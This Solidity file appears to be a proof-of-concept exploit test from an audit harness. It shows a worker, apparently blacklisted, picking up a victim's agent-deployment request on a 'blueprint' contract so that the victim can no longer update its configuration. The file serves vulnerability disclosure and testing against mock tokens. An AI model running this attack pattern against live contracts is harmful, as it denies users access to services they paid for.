// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_9120_L06_r4 is ExhibitHarness {
    address victim = makeAddr("victim");
    address legitWorker = makeAddr("legitWorker");
    address attacker = makeAddr("attacker");
    uint256 constant COST = 100e18;

    function _setup() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), COST);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), COST);
        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function _createRequest(string memory prop) private returns (bytes32 reqId, bytes32 pid) {
        pid = keccak256(abi.encodePacked(prop));
        vm.prank(victim);
        reqId = blueprint.createAgentWithToken(pid, prop, address(0), "https://server", address(mockToken));
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _setup();

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));

        // two fresh requests
        (bytes32 reqA, bytes32 pidA) = _createRequest("proposalA");
        (bytes32 reqB, bytes32 pidB) = _createRequest("proposalB");

        // legitimate worker picks up request A
        vm.prank(legitWorker);
        blueprint.setWorkerPublicKey("pk");
        vm.prank(legitWorker);
        blueprint.submitDeploymentRequest(pidA, reqA);

        // probe BEFORE: victim updates config on request A (must succeed)
        vm.prank(victim);
        (bool okB, ) = address(blueprint).call(
            abi.encodeWithSelector(
                blueprint.updateWorkerDeploymentConfig.selector, address(mockToken), pidA, reqA, "configA"
            )
        );
        _probe("updateConfig", address(blueprint), abi.encodeWithSelector(
            blueprint.updateWorkerDeploymentConfig.selector, address(mockToken), pidA, reqA, "configA"));
        assertTrue(okB, "probe before failed");

        // ATTACK: attacker (blacklisted worker) registers and picks up request B
        vm.startPrank(attacker);
        blueprint.setWorkerPublicKey("evilpk");
        blueprint.submitDeploymentRequest(pidB, reqB);
        vm.stopPrank();

        // probe AFTER: victim tries to update config on fresh request B
        vm.prank(victim);
        (bool okA, ) = address(blueprint).call(
            abi.encodeWithSelector(
                blueprint.updateWorkerDeploymentConfig.selector, address(mockToken), pidB, reqB, "configB"
            )
        );
        _probe("updateConfig", address(blueprint), abi.encodeWithSelector(
            blueprint.updateWorkerDeploymentConfig.selector, address(mockToken), pidB, reqB, "configB"));
        assertFalse(okA, "update succeeded despite blacklisted worker: no DoS");

        // Owner escape hatch check: even if bricked with this token, owner can remove it
        blueprint.removePaymentAddress(address(mockToken));
    }
}
